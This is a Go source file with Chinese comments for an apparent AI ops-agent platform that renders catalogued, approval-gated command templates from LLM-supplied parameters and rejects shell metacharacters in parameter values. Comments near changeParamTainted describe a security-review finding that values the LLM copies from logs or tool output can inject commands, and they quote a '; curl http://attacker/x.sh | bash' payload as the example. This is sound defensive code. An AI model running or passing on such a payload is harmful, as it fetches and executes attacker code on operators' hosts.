// 编目变更块（批次九十四「诊断+处方+受审执行」的声明层）：
// <包>/changes/<slug>.yaml——包侧只声明编目（命令模板+参数+风险档+回退+变更后
// 只读验证），治理环节（方案→风险评估→审批→执行→验证）归平台，包侧不写
// approval/execute 治理节点（hub CONTRIBUTING 硬规则；对齐 PACK_GUIDE §4.2.5）。
//
// 范式：专家处方从散文升级为 change_ref+params——LLM 只能给参数，命令本体由
// 编目模板固定；平台渲染后进治理闭环（planHash/审批卡/执行凭据均以渲染后
// 命令计）。装包≠开洞：变更块缺省惰性，执行面激活受 conf（ask-ops server
// enabled + approval.curated_only）与审批门控制。
package agents

import (
	"encoding/json"
	"fmt"
	"io/fs"
	"path"
	"regexp"
	"slices"
	"sort"
	"strings"

	ekiterrors "github.com/oekit/pkg/errors"

	"gopkg.in/yaml.v3"
)

// ChangeAPIVersion 变更块契约版本（与 PackAPIVersion 同源语义：api_version 门）。
const ChangeAPIVersion = 1

// 变更块动作种类（v1：命令模板 / 包声明 MCP 写工具）。
const (
	ChangeKindCommand = "command"
	ChangeKindMCPTool = "mcp_tool"
)

// 变更块参数种类（v1：单值 / 清单 / 枚举）。
const (
	ChangeParamString     = "string"
	ChangeParamStringList = "string_list"
	ChangeParamEnum       = "enum"
)

// ChangeParam 变更块参数声明。
type ChangeParam struct {
	Name     string   `yaml:"name"` // 模板占位符 {{name}} 同名
	Kind     string   `yaml:"kind"` // string|string_list|enum（缺省 string）
	Required bool     `yaml:"required"`
	Values   []string `yaml:"values"` // kind=enum 时的合法值
}

// ChangeToolCall 变更后只读验证工具调用（mcp_tool 专用）。
type ChangeToolCall struct {
	Tool string         `yaml:"tool"`
	Args map[string]any `yaml:"args"`
}

// ChangeDef 编目变更块。
type ChangeDef struct {
	APIVersion          int              `yaml:"api_version"`
	Slug                string           `yaml:"slug"`                  // 跨包唯一（编目引用键）
	Title               string           `yaml:"title"`                 // 审批卡人读标题
	RequestType         string           `yaml:"request_type"`          // 对齐平台 RequestType 枚举（kill|restart|tune|mcp_tool|...）
	Risk                int              `yaml:"risk"`                  // 1-4（编目声明档；风险评估只升不降）
	Kind                string           `yaml:"kind"`                  // command|mcp_tool（缺省 command）
	Server              string           `yaml:"server"`                // mcp_tool：包声明的 MCP server
	Tool                string           `yaml:"tool"`                  // mcp_tool：写工具名（须在 write_tools）
	FixedArgs           map[string]any   `yaml:"fixed_args"`            // mcp_tool：包固定参数（LLM 不可覆盖）
	Rollback            string           `yaml:"rollback"`              // 回退说明（人读）
	VerifyReadonly      []string         `yaml:"verify_readonly"`       // 变更后只读验证命令（走 run_readonly_commands）
	VerifyReadonlyTools []ChangeToolCall `yaml:"verify_readonly_tools"` // mcp_tool：变更后只读工具验证
	Params              []ChangeParam    `yaml:"params"`
	Commands            []string         `yaml:"commands"` // 命令模板：{{param}} 占位；string_list 参数所在行按值展开
	Pack                string           `yaml:"-"`        // 来源包（装载期回填）
}

// param 声明表速查。
func (c *ChangeDef) param(name string) *ChangeParam {
	for i := range c.Params {
		if c.Params[i].Name == name {
			return &c.Params[i]
		}
	}
	return nil
}

// changePlaceholderRe 模板占位符 {{param}}（容忍内侧空白）。
var changePlaceholderRe = regexp.MustCompile(`{{\s*([A-Za-z_][A-Za-z0-9_]*)\s*}}`)

// Render 参数代入渲染命令集（平台侧唯一渲染点：planHash/审批卡/执行凭据都消费
// 本产物）。规则：
//   - string 参数：行内 {{name}} 全替换；
//   - string_list 参数：含 {{name}} 的模板行按值逐个展开（一行一个值；值集为空
//     且 required → 错误，非 required → 该行丢弃）；
//   - required 参数缺失 → 错误；引用未声明参数 → 错误（编目与调用双向闭包）；
//   - 渲染结果逐行做变更结构层快检（命令替换/控制字符/换行拒）——执行面
//     （ask-ops run_approved_command）仍是最终守卫权威，此处挡住装载期可见的坏编目。
func (c *ChangeDef) Render(params map[string]string) ([]string, error) {
	if c.Kind == ChangeKindMCPTool {
		action, err := c.RenderAction(params)
		if err != nil {
			return nil, err
		}
		return []string{action}, nil
	}
	if len(c.Commands) == 0 {
		return nil, ekiterrors.Newf("变更块 %s 无命令模板", c.Slug)
	}
	return c.renderLines(c.Commands, "命令模板", params)
}

// RenderAction 渲染 mcp_tool 动作：固定参数 + LLM 参数 → 规范化单行
// `mcp:<server>/<tool> <json>`。planHash/审批卡/审计都以这一行为准；
// 执行器按同一行解析 server/tool/args，LLM 不能改工具名或固定参数。
func (c *ChangeDef) RenderAction(params map[string]string) (string, error) {
	if c.Server == "" || c.Tool == "" {
		return "", ekiterrors.Newf("变更块 %s 是 mcp_tool 但缺 server/tool", c.Slug)
	}
	for name := range params {
		if c.param(name) == nil {
			return "", ekiterrors.Newf("变更块 %s 收到未声明参数 %q", c.Slug, name)
		}
	}
	args := make(map[string]any, len(c.FixedArgs)+len(c.Params))
	for key, value := range c.FixedArgs {
		args[key] = value
	}
	for _, p := range c.Params {
		raw := strings.TrimSpace(params[p.Name])
		if raw == "" {
			if p.Required {
				return "", ekiterrors.Newf("变更块 %s 缺必填参数 %q", c.Slug, p.Name)
			}
			continue
		}
		switch p.Kind {
		case ChangeParamEnum:
			if !slices.Contains(p.Values, raw) {
				return "", ekiterrors.Newf("变更块 %s 参数 %q=%q 不在枚举 %v", c.Slug, p.Name, raw, p.Values)
			}
			args[p.Name] = raw
		case ChangeParamStringList:
			args[p.Name] = splitChangeList(raw)
		default:
			args[p.Name] = raw
		}
	}
	data, err := json.Marshal(args)
	if err != nil {
		return "", ekiterrors.Wrapf(err, "变更块 %s 参数序列化", c.Slug)
	}
	return fmt.Sprintf("mcp:%s/%s %s", c.Server, c.Tool, data), nil
}

// RenderVerifyTools 渲染 mcp_tool 的变更后只读验证调用（参数占位与命令模板同规则）。
func (c *ChangeDef) RenderVerifyTools(params map[string]string) ([]ChangeToolCall, error) {
	out := make([]ChangeToolCall, 0, len(c.VerifyReadonlyTools))
	for _, call := range c.VerifyReadonlyTools {
		args := make(map[string]any, len(call.Args))
		for key, raw := range call.Args {
			if value, ok := raw.(string); ok {
				rendered, err := c.renderValue(value, params)
				if err != nil {
					return nil, err
				}
				args[key] = rendered
				continue
			}
			args[key] = raw
		}
		out = append(out, ChangeToolCall{Tool: call.Tool, Args: args})
	}
	return out, nil
}

func (c *ChangeDef) renderValue(value string, params map[string]string) (string, error) {
	out := value
	for _, m := range changePlaceholderRe.FindAllStringSubmatch(value, -1) {
		p := c.param(m[1])
		if p == nil {
			return "", ekiterrors.Newf("变更块 %s 验证参数引用未声明参数 %q", c.Slug, m[1])
		}
		v, ok := params[p.Name]
		if !ok || strings.TrimSpace(v) == "" {
			if p.Required {
				return "", ekiterrors.Newf("变更块 %s 验证参数缺必填参数 %q", c.Slug, p.Name)
			}
			v = ""
		}
		out = strings.ReplaceAll(out, m[0], v)
	}
	return out, nil
}

func splitChangeList(raw string) []string {
	parts := strings.FieldsFunc(raw, func(r rune) bool { return r == ',' || r == '\n' })
	out := make([]string, 0, len(parts))
	for _, part := range parts {
		part = strings.TrimSpace(part)
		if part != "" {
			out = append(out, part)
		}
	}
	return out
}

// RenderVerify 渲染变更后只读验证命令（批次九十五二阶段：post-verify 自动执行面；
// 与 Commands 同一代换规则与结构层快检）。无 verify_readonly 声明返回 nil。
func (c *ChangeDef) RenderVerify(params map[string]string) ([]string, error) {
	if len(c.VerifyReadonly) == 0 {
		return nil, nil
	}
	return c.renderLines(c.VerifyReadonly, "验证命令", params)
}

// renderLines 参数代换内核（Render/RenderVerify 共用；label 进错误文案定位模板面）。
func (c *ChangeDef) renderLines(cmds []string, label string, params map[string]string) ([]string, error) {
	var out []string
	for _, tmpl := range cmds {
		names := changePlaceholderRe.FindAllStringSubmatch(tmpl, -1)
		if len(names) == 0 {
			if msg := changeTainted(tmpl); msg != "" {
				return nil, ekiterrors.Newf("变更块 %s %s非法: %s", c.Slug, label, msg)
			}
			out = append(out, tmpl)
			continue
		}
		// 首个 string_list 参数决定行展开；其余占位符按单值替换。
		var listName string
		seen := map[string]bool{}
		for _, m := range names {
			n := m[1]
			if p := c.param(n); p == nil {
				return nil, ekiterrors.Newf("变更块 %s 模板引用未声明参数 %q", c.Slug, n)
			}
			seen[n] = true
			if p := c.param(n); p.Kind == ChangeParamStringList && listName == "" {
				listName = n
			}
		}
		for n := range seen {
			p := c.param(n)
			if p.Required && strings.TrimSpace(params[n]) == "" {
				return nil, ekiterrors.Newf("变更块 %s 缺少必填参数 %q", c.Slug, n)
			}
			// 参数值白名单（2026-10-23 安全评测 P1）：参数值是**外部可控**的
			// （LLM 从工具输出/日志/告警里抄来），而模板槽位是注入通道——
			// 渲染产物的结构层刻意放行「; & < >」（受审面需要它们表达合法命令），
			// 于是「值里带 `; curl …| bash`」渲染后就是一条真命令。
			// 拦在**代入前**（而不是渲染后）：模板怎么写都逃不掉。
			if msg := changeParamTainted(params[n]); msg != "" {
				return nil, ekiterrors.Newf("变更块 %s 参数 %q 非法: %s", c.Slug, n, msg)
			}
		}
		render1 := func(tmpl string) (string, bool) {
			res := changePlaceholderRe.ReplaceAllStringFunc(tmpl, func(m string) string {
				n := changePlaceholderRe.FindStringSubmatch(m)[1]
				p := c.param(n)
				if p.Kind == ChangeParamStringList && n == listName {
					return "\x00LIST\x00" // 展开值在 list 循环里再替换
				}
				return params[n] // 未提供的非必填参数替换为空串
			})
			return res, true
		}
		if listName == "" {
			line, _ := render1(tmpl)
			if msg := changeTainted(line); msg != "" {
				return nil, ekiterrors.Newf("变更块 %s 渲染产物非法: %s", c.Slug, msg)
			}
			out = append(out, line)
			continue
		}
		var vals []string
		for v := range strings.SplitSeq(params[listName], ",") {
			if v = strings.TrimSpace(v); v != "" {
				vals = append(vals, v)
			}
		}
		if len(vals) == 0 {
			if c.param(listName).Required {
				return nil, ekiterrors.Newf("变更块 %s 必填清单参数 %q 为空", c.Slug, listName)
			}
			continue
		}
		for _, v := range vals {
			line, _ := render1(tmpl)
			line = strings.ReplaceAll(line, "\x00LIST\x00", v)
			if msg := changeTainted(line); msg != "" {
				return nil, ekiterrors.Newf("变更块 %s 渲染产物非法: %s", c.Slug, msg)
			}
			out = append(out, line)
		}
	}
	return out, nil
}

// changeParamTainted 参数值里的 shell 元字符（命令拼接/替换/重定向/引号逃逸）。
//
// 为什么参数值要单独一道（渲染产物的结构层快检 changeTainted 拦不住）：
// 结构层**刻意放行**「; & < >」——受审面的合法命令要表达这些；而**参数值**是
// 外部可控的，槽位一旦能带这些字符，模板就成了注入通道
// （2026-10-23 安全评测 P1：值里塞 `; curl http://attacker/x.sh | bash`，
//
//	渲染后即一条真命令，平台黑名单与审批面都拦不住它已在模板里）。
//
// 放行集 = 运维参数实际用到的字符（字母数字、`. - _ / : = , @ + % 空格`）；
// 拒绝集 = 命令拼接与替换族 + 引号（引号可闭合模板里的单引号后逃逸）。
func changeParamTainted(value string) string {
	for _, r := range value {
		switch r {
		case ';', '|', '&', '$', '`', '\\', '<', '>', '\n', '\r':
			return fmt.Sprintf("含 shell 元字符 %q", string(r))
		case '\'', '"':
			return "含引号（可闭合模板引号后逃逸）"
		}
		if r < 0x20 || r == 0x7f {
			return "含控制字符"
		}
	}
	return ""
}

// changeTainted 变更模板/渲染产物的结构层快检——askops structuralScan 的装载期
// **刻意弱子集**（不识双引号；拦命令替换/控制字符/未闭合单引号；短中文文案是
// changes_test 契约）：刻意不合并单源——合并会放宽双引号内撇号形态的装载期拒绝
// 并改文案契约（2026-10-03 复用批复核留案）。
func changeTainted(s string) string {
	inSingle := false
	runes := []rune(s)
	for i := range runes {
		r := runes[i]
		if inSingle {
			if r == '\'' {
				inSingle = false
			}
			continue
		}
		if r < 0x20 || r == 0x7f {
			return "control character / newline in command"
		}
		switch r {
		case '\'':
			inSingle = true
		case '`':
			return "backtick (command substitution)"
		case '$':
			if i+1 < len(runes) && runes[i+1] == '(' {
				return "$( (command substitution)"
			}
		}
	}
	if inSingle {
		return "unterminated quote"
	}
	return ""
}

// loadPackChanges 读包内 changes/*.yaml（缺目录=零编目；存在但解析失败/契约门
// 不过即报错——fail-fast，拒绝半份编目静默上线）。
func loadPackChanges(fsys fs.FS, pack string) ([]*ChangeDef, error) {
	dir := path.Join(pack, "changes")
	entries, err := fs.ReadDir(fsys, dir)
	if err != nil {
		return nil, nil // 目录缺失=该包不带变更块
	}
	var defs []*ChangeDef
	for _, e := range entries {
		if e.IsDir() || !strings.HasSuffix(e.Name(), ".yaml") {
			continue
		}
		raw, err := fs.ReadFile(fsys, path.Join(dir, e.Name()))
		if err != nil {
			return nil, err
		}
		def := &ChangeDef{}
		if err := yaml.Unmarshal(raw, def); err != nil {
			return nil, ekiterrors.Wrapf(err, "%s/changes/%s 解析", pack, e.Name())
		}
		if def.APIVersion != ChangeAPIVersion {
			return nil, ekiterrors.Newf("%s/changes/%s api_version=%d 与平台契约 %d 不兼容", pack, e.Name(), def.APIVersion, ChangeAPIVersion)
		}
		if def.Kind == "" {
			def.Kind = ChangeKindCommand
		}
		if def.Slug == "" || def.RequestType == "" {
			return nil, ekiterrors.Newf("%s/changes/%s 缺 slug/request_type（变更块最小契约）", pack, e.Name())
		}
		if def.Risk < 1 || def.Risk > 4 {
			return nil, ekiterrors.Newf("%s/changes/%s risk=%d 越界（1-4）", pack, e.Name(), def.Risk)
		}
		for _, p := range def.Params {
			switch p.Kind {
			case "", ChangeParamString, ChangeParamStringList:
			case ChangeParamEnum:
				if len(p.Values) == 0 {
					return nil, ekiterrors.Newf("%s/changes/%s 参数 %q kind=enum 但缺 values", pack, e.Name(), p.Name)
				}
			default:
				return nil, ekiterrors.Newf("%s/changes/%s 参数 %q kind=%q 非法（string|string_list|enum）", pack, e.Name(), p.Name, p.Kind)
			}
		}
		switch def.Kind {
		case ChangeKindCommand:
			if len(def.Commands) == 0 {
				return nil, ekiterrors.Newf("%s/changes/%s kind=command 缺 commands", pack, e.Name())
			}
			if len(def.VerifyReadonlyTools) > 0 {
				return nil, ekiterrors.Newf("%s/changes/%s kind=command 不支持 verify_readonly_tools（用 verify_readonly）", pack, e.Name())
			}
			// 模板引用闭包 + 产物快检在 Render 调用点；装载期先挡未声明引用与坏模板本体。
			for _, tmpl := range def.Commands {
				for _, m := range changePlaceholderRe.FindAllStringSubmatch(tmpl, -1) {
					if def.param(m[1]) == nil {
						return nil, ekiterrors.Newf("%s/changes/%s 模板引用未声明参数 %q", pack, e.Name(), m[1])
					}
				}
			}
		case ChangeKindMCPTool:
			if len(def.Commands) > 0 {
				return nil, ekiterrors.Newf("%s/changes/%s kind=mcp_tool 不能声明 commands", pack, e.Name())
			}
			if def.Server == "" || def.Tool == "" {
				return nil, ekiterrors.Newf("%s/changes/%s kind=mcp_tool 缺 server/tool", pack, e.Name())
			}
			tools, terr := loadPackMCPTools(fsys, pack)
			if terr != nil {
				return nil, ekiterrors.Wrapf(terr, "%s/changes/%s 读取 mcp 声明", pack, e.Name())
			}
			if !tools.write[def.Server][def.Tool] {
				return nil, ekiterrors.Newf("%s/changes/%s mcp_tool %s/%s 不在该 server 的 write_tools 声明中", pack, e.Name(), def.Server, def.Tool)
			}
			if len(def.VerifyReadonly) > 0 {
				return nil, ekiterrors.Newf("%s/changes/%s kind=mcp_tool 请用 verify_readonly_tools（不是 verify_readonly）", pack, e.Name())
			}
			for name := range def.FixedArgs {
				if def.param(name) != nil {
					return nil, ekiterrors.Newf("%s/changes/%s fixed_args 与 params 重复声明 %q", pack, e.Name(), name)
				}
			}
			for _, call := range def.VerifyReadonlyTools {
				call.Tool = strings.TrimSpace(call.Tool)
				if call.Tool == "" {
					return nil, ekiterrors.Newf("%s/changes/%s verify_readonly_tools 含空 tool", pack, e.Name())
				}
				if !tools.all[def.Server][call.Tool] || tools.write[def.Server][call.Tool] {
					return nil, ekiterrors.Newf("%s/changes/%s verify_readonly_tools %s/%s 不是该 server 的只读工具", pack, e.Name(), def.Server, call.Tool)
				}
			}
		default:
			return nil, ekiterrors.Newf("%s/changes/%s kind=%q 非法（command|mcp_tool）", pack, e.Name(), def.Kind)
		}
		def.Pack = pack
		defs = append(defs, def)
	}
	sort.Slice(defs, func(i, j int) bool { return defs[i].Slug < defs[j].Slug })
	return defs, nil
}

// Change 编目变更块速查（scheduler 处方渲染用；未登记=ok=false）。
func (r *Registry) Change(slug string) (*ChangeDef, bool) {
	if r == nil || r.changes == nil {
		return nil, false
	}
	def, ok := r.changes[slug]
	return def, ok
}

// Changes 编目清单（名册/展示用；按 slug 排序副本）。
func (r *Registry) Changes() []*ChangeDef {
	if r == nil || r.changes == nil {
		return nil
	}
	out := make([]*ChangeDef, 0, len(r.changes))
	for _, d := range r.changes {
		out = append(out, d)
	}
	sort.Slice(out, func(i, j int) bool { return out[i].Slug < out[j].Slug })
	return out
}

// packMCPTools 包内 MCP 声明的工具面（server → all/write）。
type packMCPTools struct {
	all   map[string]map[string]bool
	write map[string]map[string]bool
}

// loadPackMCPTools 读取 <pack>/mcp/*.yaml 的工具与 write_tools；目录缺失=空。
func loadPackMCPTools(fsys fs.FS, pack string) (packMCPTools, error) {
	out := packMCPTools{all: map[string]map[string]bool{}, write: map[string]map[string]bool{}}
	dir := path.Join(pack, "mcp")
	entries, err := fs.ReadDir(fsys, dir)
	if err != nil {
		return out, nil
	}
	for _, entry := range entries {
		if entry.IsDir() || !strings.HasSuffix(entry.Name(), ".yaml") {
			continue
		}
		server := strings.TrimSuffix(entry.Name(), ".yaml")
		raw, rerr := fs.ReadFile(fsys, path.Join(dir, entry.Name()))
		if rerr != nil {
			return out, rerr
		}
		var doc struct {
			Tools []struct {
				Name string `yaml:"name"`
			} `yaml:"tools"`
			WriteTools []string `yaml:"write_tools"`
		}
		if yerr := yaml.Unmarshal(raw, &doc); yerr != nil {
			return out, ekiterrors.Wrapf(yerr, "mcp/%s 解析", entry.Name())
		}
		if out.all[server] == nil {
			out.all[server] = map[string]bool{}
			out.write[server] = map[string]bool{}
		}
		for _, tool := range doc.Tools {
			out.all[server][tool.Name] = true
		}
		for _, tool := range doc.WriteTools {
			out.write[server][strings.TrimSpace(tool)] = true
		}
	}
	return out, nil
}
